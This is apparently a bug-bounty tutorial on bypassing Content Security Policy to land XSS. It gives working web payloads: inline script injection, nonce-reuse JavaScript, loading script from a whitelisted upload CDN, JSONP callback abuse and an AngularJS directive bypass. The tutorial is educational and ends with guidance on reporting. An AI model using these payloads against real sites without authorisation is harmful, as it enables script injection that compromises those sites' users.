# Bypassing Content Security Policy (CSP)

## Analysing the Target Application

CSP (Content Security Policy) is an HTTP response header that tells the browser which sources of scripts, styles, and other resources are allowed. It's the main defense against XSS.

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com
```

This blocks inline scripts and external scripts from any domain except `self` and `cdn.example.com`.

### Reading the CSP

```bash
# Check CSP in response headers
curl -I https://targetsite.com | grep -i content-security

# Or in Burp — check the response headers for every request
```

### Analysing CSP with CSP Evaluator

Google's CSP Evaluator automatically finds weaknesses:

```
https://csp-evaluator.withgoogle.com/
```

Paste the CSP value and it highlights bypass opportunities.

### Common weak CSP patterns

| Weakness | Example | Issue |
|---|---|---|
| `unsafe-inline` | `script-src 'self' 'unsafe-inline'` | Inline scripts allowed — XSS works directly |
| `unsafe-eval` | `script-src 'self' 'unsafe-eval'` | `eval()` allowed |
| Wildcard | `script-src *` | Any domain allowed |
| CDN with uploads | `script-src https://cdn.targetsite.com` | If I can upload JS to that CDN |
| JSONP endpoints | `script-src https://trusted.com` | If trusted.com has a JSONP endpoint |

---

## Bypassing Basic Filtering

### When `unsafe-inline` is present

```
Content-Security-Policy: script-src 'self' 'unsafe-inline'
```

Inline scripts work — no bypass needed:

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
```

### Nonce-based CSP bypass

```
Content-Security-Policy: script-src 'nonce-RANDOM123'
```

Only `<script nonce="RANDOM123">` executes. If the nonce is predictable or reused:

```html
<script nonce="RANDOM123">alert(1)</script>
```

If I can find the nonce value (it's in the HTML of the page), and I have stored XSS, inject a script with the correct nonce:

```javascript
// Extract nonce from existing script tags and use it
var nonce = document.querySelector('script[nonce]').nonce;
var s = document.createElement('script');
s.nonce = nonce;
s.text = 'alert(1)';
document.head.appendChild(s);
```

---

## Discovering an XSS in a CSP Enabled Application

### Whitelisted CDN with user-controlled content

If the CSP whitelists a CDN where I can upload files:

```
script-src https://cdn.targetsite.com
```

If `cdn.targetsite.com` hosts user-uploaded JS files:

```
1. Upload a JS file: alert(1)
2. Inject XSS that loads from the whitelisted CDN:
   <script src="https://cdn.targetsite.com/uploads/my_script.js"></script>
3. The script executes — CSP allows it because it comes from the whitelisted domain
```

### JSONP bypass

If the CSP whitelist includes a domain that has a JSONP endpoint:

```
Content-Security-Policy: script-src 'self' https://api.google.com
```

Google has JSONP endpoints. If I can control the callback parameter:

```html
<script src="https://api.google.com/some/jsonp?callback=alert(1)"></script>
```

The browser loads this as a script from the trusted domain — CSP allows it. The response is `alert(1)(...)` — executes.

### AngularJS CSP bypass

Some AngularJS versions can be abused even under strict CSP using template injection without `eval()`:

```html
<!-- If ng-app is present on the page -->
<div ng-app ng-csp>
  <input ng-focus="$event.view.alert(1)">
</div>
```

AngularJS processes this without `eval()` — bypasses CSP rules that don't account for AngularJS.

### Reporting CSP bypasses

A CSP bypass elevates an XSS finding that would otherwise be blocked. Document:
1. The CSP header value
2. The weakness identified (whitelisted domain with JSONP, etc.)
3. The specific bypass technique
4. Proof the XSS fires despite CSP being present

---


_@kayShahbaaz (kayn0x)_
